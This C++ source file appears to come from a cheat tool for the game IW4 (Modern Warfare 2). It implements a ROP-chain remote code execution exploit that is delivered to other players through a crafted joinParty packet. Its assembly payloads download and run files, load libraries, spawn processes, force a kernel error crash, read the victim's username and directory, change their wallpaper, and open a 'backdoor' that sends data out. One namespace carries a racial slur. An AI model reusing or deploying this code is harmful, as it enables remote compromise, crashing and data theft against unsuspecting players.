//=====================================================================================

#include "../../StdAfx.hpp"

//=====================================================================================

namespace iw4
{
	namespace rce
	{
		rop_chain::rop_chain()
		{
			reset();
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::reset()
		{
			stack.clear();
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::write_byte(stack_type address, stack_type value)
		{
			stack.push(gadgets::pop_ecx);
			stack.push(address);
			stack.push(gadgets::pop_eax);
			stack.push(value);
			stack.push(gadgets::mov_dwptr_ecx_al);
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::write_short(stack_type address, stack_type value)
		{
			stack.push(gadgets::pop_ecx);
			stack.push(address);
			stack.push(gadgets::pop_eax);
			stack.push(value);
			stack.push(gadgets::mov_dwptr_ecx_ax);
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::write_int(stack_type address, stack_type value)
		{
			stack.push(gadgets::pop_ecx);
			stack.push(address);
			stack.push(gadgets::pop_eax);
			stack.push(value);
			stack.push(gadgets::mov_dwptr_ecx_eax);
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::write_float(stack_type address, std::float_t value)
		{
			write_int(address, convert_to_stack_type(value));
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::write_vector(ImVec3* address, ImVec3 value)
		{
			write_int(convert_to_stack_type(&address->x), convert_to_stack_type(value.x));
			write_int(convert_to_stack_type(&address->y), convert_to_stack_type(value.y));
			write_int(convert_to_stack_type(&address->z), convert_to_stack_type(value.z));
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::write_data(stack_type address, std::string data)
		{
			while ((data.length() + 1) % 0x4)
			{
				data.push_back('\0');
			}

			stack.push(gadgets::pop_ebx_pop_ecx);

			for (auto i{ 0u }; i < data.length(); i += 0x4)
			{
				stack.push(address + i);
				stack.push(convert_to_stack_type(data.data() + i));
				stack.push(gadgets::mov_dwptr_ebx_ecx_pop_ebx_pop_ecx);
			}

			stack.push(0);
			stack.push(0);
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::cdecl_call(stack_type address, std::vector<stack_type> args, bool pointer)
		{
			if (args.size() <= gadgets::arg_count.size())
			{
				if (pointer)
				{
					stack.push(gadgets::pop_eax);
					stack.push(address);
					stack.push(gadgets::mov_eax_dwptr_eax);
					stack.push(gadgets::call_eax);
				}

				else
				{
					stack.push(address);
				}

				if (!args.empty())
				{
					stack.push(gadgets::arg_count[args.size() - 1]);

					for (auto& arg : args)
					{
						stack.push(arg);
					}
				}
			}
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::std_call(stack_type address, std::vector<stack_type> args, bool pointer)
		{
			if (pointer)
			{
				stack.push(gadgets::pop_eax);
				stack.push(address);
				stack.push(gadgets::mov_eax_dwptr_eax);
				stack.push(gadgets::call_eax);
			}

			else
			{
				stack.push(address);
			}

			for (auto& arg : args)
			{
				stack.push(arg);
			}
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::set_payload_arg(stack_type index, stack_type value)
		{
			write_int(payload_arg_offset(index), value);
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::add_payload(stack_type address, void* payload, std::vector<stack_type> args)
		{
			if (args.size() <= gadgets::arg_count.size())
			{
				write_payload(address, payload);
				execute_payload(address, args);
			}
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::allocate_payload(stack_type address, stack_type size)
		{
			std_call(offsets::iat_VirtualAlloc, { 0, size, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE });

			stack.push(gadgets::pop_ecx);
			stack.push(address);
			stack.push(gadgets::mov_dwptr_ecx_eax);
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::write_payload(stack_type address, void* payload)
		{
			auto shell_code = convert_to_shellcode(payload);

			allocate_payload(address, shell_code.length());

			for (auto i{ 0u }; i < shell_code.length(); i += 0x4)
			{
				if (i == 0)
				{
					stack.push(gadgets::pop_esi);
					stack.push(convert_to_stack_type(shell_code.data() + i));
					stack.push(gadgets::mov_dwptr_eax_esi_pop_esi);
				}

				else
				{
					stack.push(convert_to_stack_type(shell_code.data() + i));
					stack.push(gadgets::add_eax_0x4);
					stack.push(gadgets::mov_dwptr_eax_esi_pop_esi);
				}
			}

			stack.push(0);
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::execute_payload(stack_type address, std::vector<stack_type> args)
		{
			stack.push(gadgets::mov_eax_dwptr_ecx);
			stack.push(gadgets::jmp_eax);

			if (!args.empty())
			{
				stack.push(gadgets::arg_count[args.size() - 1]);

				for (auto& arg : args)
				{
					stack.push(arg);
				}
			}

			free_payload();
		}
		/*
		//=====================================================================================
		*/
		void rop_chain::free_payload()
		{
			stack.push(gadgets::push_0x8000_push_0x0_push_eax_call_ds_virtualfree);
		}
		/*
		//=====================================================================================
		*/
		bool join_party::send(rop_chain& exploit, std::int32_t num)
		{
			auto result = false;
			std::string data;

			if (prep(exploit, data))
			{
				exploits.send_out_of_band(num, data);
				result = true;
			}

			else
			{
				notify::error("Rop chain exceeds limit: +%i gadgets", exploit.stack.size() - max_gadgets);
				result = false;
			}

			exploit.reset();
			return result;
		}
		/*
		//=====================================================================================
		*/
		bool join_party::send(rop_chain& exploit, structures::netadr_s adr)
		{
			auto result = false;
			std::string data;

			if (prep(exploit, data))
			{
				exploits.send_out_of_band(adr, data);
				result = true;
			}

			else
			{
				notify::error("Rop chain exceeds limit: +%i gadgets", exploit.stack.size() - max_gadgets);
				result = false;
			}

			exploit.reset();
			return result;
		}
		/*
		//=====================================================================================
		*/
		bool join_party::prep(rop_chain& exploit, std::string& data)
		{
			rop_chain prologue;
			for (auto i{ 0 }; i < max_clients; i++) prologue.stack.push(i);
			prologue.write_int(0x5AF1B80, 0x1);

			exploit.stack.prepend(prologue.stack.get());
			exploit.add_payload(memory_pointer, &restore_stack_payload);
			exploit.stack.push(gadgets::mov_esp_ebp_pop_ebp);

			if (exploit.stack.size() <= max_gadgets)
			{
				auto stack_buffer = ""s;

				for (auto& i : exploit.stack.get())
				{
					stack_buffer.append(std::to_string(i));
					stack_buffer.append(" ");
				}

				data = niggerware::utils::string::va("1joinParty 149 1 1 0 0 0 %i 0 %s", exploit.stack.size(), stack_buffer.data());

				return true;
			}

			return false;
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void restore_stack_payload(arg_empty)
		{
			__asm
			{
				lea ebp, [esp]

			loop_start:
				add ebp, 0x4
				cmp dword ptr[ebp + 0x4], 0x4C7892
				jne loop_start

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void virtual_protect_payload(arg_empty)
		{
			__asm
			{
				get_stack_args

				push 0x6F4C52		// "kernel32.dll"
				call ds : 0x67D1FC	// GetModuleHandleA

				push stack_arg(0)	// "VirtualProtect"
				push eax
				call ds : 0x67D210	// GetProcAddress

				push 0xFA6607		// lpflOldProtect
				push stack_arg(1)	// flNewProtect
				push stack_arg(2)	// dwSize
				push stack_arg(3)	// lpAddress
				call eax

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void download_file_payload(arg_empty)
		{
			__asm
			{
				get_stack_args

				push 0
				push 0
				push 0x1B89BB8		// storageTasks

				mov eax, 0x568580	// TaskManager_GetOpenTaskSlot
				call eax

				push eax
				push stack_arg(0)	// callback
				push stack_arg(1)	// dst
				push stack_arg(2)	// url

				mov eax, 0x56B7D0	// DL_GetHTTPFileToDisk
				call eax

				add esp, 0x1C

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void adjust_privilege_payload(arg_empty)
		{
			__asm
			{
				get_stack_args

				push stack_arg(0)	// "ntdll.dll"
				call ds : 0x67D1FC	// GetModuleHandleA

				push stack_arg(1)	// "RtlAdjustPrivilege"
				push eax
				call ds : 0x67D210	// GetProcAddress

				push 0xFA6607		// Enabled
				push 0				// CurrentThread
				push 1				// Enable
				push 19				// Privilege
				call eax

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void kernel_error_payload(arg_empty)
		{
			__asm
			{
				get_stack_args

				push stack_arg(0)	// "ntdll.dll"
				call ds : 0x67D1FC	// GetModuleHandleA

				push stack_arg(1)	// "NtRaiseHardError"
				push eax
				call ds : 0x67D210	// GetProcAddress

				push 0xFA6607		// Response
				push 6				// ResponseOption
				push 0				// Parameters
				push 0				// UnicodeStringParameterMask
				push 0				// NumberOfParameters
				push 0xDEADBEEF		// ErrorStatus
				call eax

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void free_library_payload(arg_empty)
		{
			__asm
			{
				get_stack_args

				push stack_arg(0)	// lpModuleName
				call ds : 0x67D1FC	// GetModuleHandleA

				push eax
				call ds : 0x67D120	// FreeLibrary

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void get_username_payload(arg_empty)
		{
			__asm
			{
				get_stack_args

				push 0x6F50D2		// "advapi32.dll"
				call ds : 0x67D1FC	// GetModuleHandleA

				push stack_arg(0)	// "GetUserNameA"
				push eax
				call ds : 0x67D210	// GetProcAddress

				push stack_arg(1)	// pcbBuffer
				push stack_arg(2)	// lpBuffer
				call eax

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void get_directory_payload(arg_empty)
		{
			__asm
			{
				get_stack_args

				push stack_arg(0)	// lpBuffer
				push stack_arg(1)	// nBufferLength
				call ds : 0x67D268	// GetCurrentDirectoryA

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void create_thread_payload(arg_empty)
		{
			__asm
			{
				get_stack_args

				push 0				// lpThreadId
				push 0				// dwCreationFlags
				push 0				// lpParameter
				push stack_arg(0)	// lpStartAddress
				push 0				// dwStackSize
				push 0				// lpThreadAttributes

				call ds : 0x67D1D0	// CreateThread

				push eax
				call ds : 0x67D190	// CloseHandle

				ret

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void create_process_payload(arg_empty)
		{
			__asm
			{
				get_stack_args

				push 0x6F4C52		// "kernel32.dll"
				call ds : 0x67D1FC	// GetModuleHandleA

				push stack_arg(0)	// "CreateProcessA"
				push eax
				call ds : 0x67D210	// GetProcAddress

				push stack_arg(1)	// lpProcessInformation
				push stack_arg(2)	// lpStartupInfo
				push 0				// lpCurrentDirectory
				push 0				// lpEnvironment
				push 0				// dwCreationFlags
				push 0				// bInheritHandles
				push 0				// lpThreadAttributes
				push 0				// lpProcessAttributes
				push 0				// lpCommandLine
				push stack_arg(3)	// lpApplicationName
				call eax

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void disable_overlay_payload(arg_empty)
		{
			__asm
			{
				get_stack_args

				push stack_arg(0)			// "GameOverlayRenderer.dll"
				call ds : 0x67D1FC			// GetModuleHandleA

				lea esi, [eax + 0x6F1A0]	// UnhookFunc

				push 0x6F5010				// "user32.dll"
				call ds : 0x67D1FC			// GetModuleHandleA

				push stack_arg(1)			// "DispatchMessageA"
				push eax
				call ds : 0x67D210			// GetProcAddress

				push 0
				push eax
				call esi

				push 0x6F5010				// "user32.dll"
				call ds : 0x67D1FC			// GetModuleHandleA

				push stack_arg(2)			// "GetMessageA"
				push eax
				call ds : 0x67D210			// GetProcAddress

				push 0
				push eax
				call esi

				add esp, 0x10

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void download_callback_payload(arg_empty)
		{
			__asm
			{
				push[esp + 0xC]

				mov eax, 0x5685C0	// TaskManager_ClearTask
				call eax

				add esp, 0x4

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void image_callback_payload(arg_empty)
		{
			__asm
			{
				get_payload_args

				push[esp + 0xC]

				mov eax, 0x5685C0	// TaskManager_ClearTask
				call eax

				push 5
				push 0
				push 0
				push payload_arg(0)
				push 0x6AB166		// "open"
				push 0
				call ds : 0x67D278	// ShellExecuteA

				add esp, 0x4

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void library_callback_payload(arg_empty)
		{
			__asm
			{
				get_payload_args

				push[esp + 0xC]

				mov eax, 0x5685C0	// TaskManager_ClearTask
				call eax

				push payload_arg(0)
				call ds : 0x67D11C	// LoadLibraryA

				add esp, 0x4

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void wallpaper_callback_payload(arg_empty)
		{
			__asm
			{
				get_payload_args

				push[esp + 0xC]

				mov eax, 0x5685C0	// TaskManager_ClearTask
				call eax

				push payload_arg(0)	// ...
				push 0x6424700		// ...
				push 0x6AD8B4		// Format
				push payload_arg(1)	// Dest

				mov eax, 0x65E697	// sprintf
				call eax

				push SPIF_UPDATEINIFILE
				push payload_arg(1)
				push 0
				push SPI_SETDESKWALLPAPER
				call ds : 0x67D338	// SystemParametersInfoA

				add esp, 0x14

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void sound_callback_payload(arg_empty)
		{
			__asm
			{
				get_payload_args

				push[esp + 0xC]

				mov eax, 0x5685C0	// TaskManager_ClearTask
				call eax

				push 0x6F3FE8		// "WINMM.dll"
				call ds : 0x67D1FC	// GetModuleHandleA

				push payload_arg(0)	// "PlaySoundA"
				push eax
				call ds : 0x67D210	// GetProcAddress

				push 0x20003		// fdwSound
				push 0				// hmod
				push payload_arg(1)	// pszSound
				call eax

				add esp, 0x4

				retn

				payload_end
			}
		}
		/*
		//=====================================================================================
		*/
		__declspec(naked) void backdoor_callback_payload(arg_empty)
		{
			__asm
			{
				get_payload_args

				push[esp + 0xC]

				mov eax, 0x5685C0	// TaskManager_ClearTask
				call eax

				push payload_arg(0)
				call ds : 0x67D11C	// LoadLibraryA

				push payload_arg(1)	// len
				push payload_arg(2)	// format
				push payload_arg(3)	// clientNum
				push 0

				mov eax, 0x4C8A00	// CL_SendBandwidthTestPacketMsg
				call eax

				add esp, 0x14

				retn

				payload_end
			}
		}
	}
}

//=====================================================================================